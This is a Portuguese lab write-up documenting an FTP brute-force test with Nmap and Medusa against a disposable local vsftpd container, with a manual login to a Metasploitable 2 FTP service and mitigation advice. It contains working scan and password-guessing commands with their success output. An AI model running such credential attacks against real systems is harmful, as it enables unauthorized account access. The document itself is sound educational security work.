# 02 — Teste de força bruta em FTP com Medusa

## Objetivo

Executar um teste controlado de autenticação em um serviço FTP de laboratório usando Kali Linux, Nmap, uma wordlist curta e Medusa.

## Ambiente utilizado no teste automatizado

- Host: Windows.
- Serviço: container Docker `ftp-lab`.
- Imagem: `fauria/vsftpd`.
- Host/porta publicados: `192.168.56.1:2121`.
- Usuário de laboratório: `labuser`.
- Ferramentas: Nmap e Medusa 2.3.

**Nota de transparência:** o resultado de força bruta com Medusa documentado aqui foi obtido contra o container dedicado `ftp-lab` em `192.168.56.1:2121`. A VM Metasploitable 2 possuía um serviço FTP próprio em `192.168.56.102:21` (vsftpd 2.3.4), que foi identificado e acessado manualmente como etapa complementar; a execução Medusa capturada não foi contra esse serviço nativo.

## 1. Inicializar o FTP de laboratório

Comando executado no Windows para criar o serviço de teste:

```powershell
docker run -d --name ftp-lab -p 192.168.56.1:2121:21 -e FTP_USER=labuser -e FTP_PASS='LabFtp2026!' fauria/vsftpd
```

Verificação do container e da porta:

```powershell
docker ps -a
Test-NetConnection 192.168.56.1 -Port 2121
```

O teste TCP retornou `TcpTestSucceeded : True`.

## 2. Identificar o serviço

No Kali:

```bash
nmap -sV -p 2121 192.168.56.1
```

Resultado observado: `2121/tcp open ftp vsftpd 3.0.2`.

## 3. Criar a wordlist

A wordlist curta tinha quatro candidatos:

```text
123456
admin
password
LabFtp2026!
```

O arquivo de exemplo está em `wordlists/senhas-ftp-lab.txt` (execute o comando a partir da raiz do repositório).

## 4. Executar o teste com Medusa

```bash
medusa -h 192.168.56.1 -n 2121 -u labuser -P wordlists/senhas-ftp-lab.txt -M ftp -t 1 -v 6
```

Resultado observado na evidência:

```text
ACCOUNT FOUND: [ftp] Host: 192.168.56.1
User: labuser
Password: LabFtp2026! [SUCCESS]
```

A senha é fictícia e foi criada exclusivamente para o container descartável do laboratório. Não a reutilize em nenhum outro serviço.

## 5. Verificação complementar do FTP da Metasploitable 2

A VM Metasploitable 2 também apresentou `21/tcp open ftp vsftpd 2.3.4` em `192.168.56.102`. Foi realizada uma conexão manual com a conta de laboratório `msfadmin` e listagem do diretório remoto. Essa etapa é complementar e não deve ser confundida com o teste Medusa contra o container `ftp-lab`.

## 6. Recomendações de mitigação

- Preferir SFTP ou FTPS, conforme a arquitetura, em vez de FTP sem criptografia.
- Desabilitar autenticação anônima quando não for necessária.
- Aplicar senhas únicas e fortes.
- Restringir acesso por firewall e rede.
- Monitorar falhas consecutivas e aplicar limitação de tentativas.
- Desativar serviços e containers de laboratório quando não estiverem em uso.

## Evidências

### Sucesso

- `01-container-ftp-iniciado.png` — container FTP criado/em execução.
- `02-conectividade-porta-2121.png` — validação TCP da porta publicada.
- `03-nmap-identificacao-vsftpd.webp` — identificação do serviço FTP.
- `04-medusa-account-found.webp` — resultado Medusa `ACCOUNT FOUND`.
- `05-metasploitable-ftp-acesso-manual-e-enumeracao.webp` — conexão manual e enumeração do FTP da VM Metasploitable 2.

### Diagnóstico

- `01-primeira-verificacao-e-falha-antes-do-container.png` — primeira verificação feita antes do container estar pronto; a falha foi corrigida ao iniciar o serviço.

## Escopo

Teste executado exclusivamente em serviço FTP local criado para fins educacionais. Não utilizar contra sistemas sem autorização expressa.
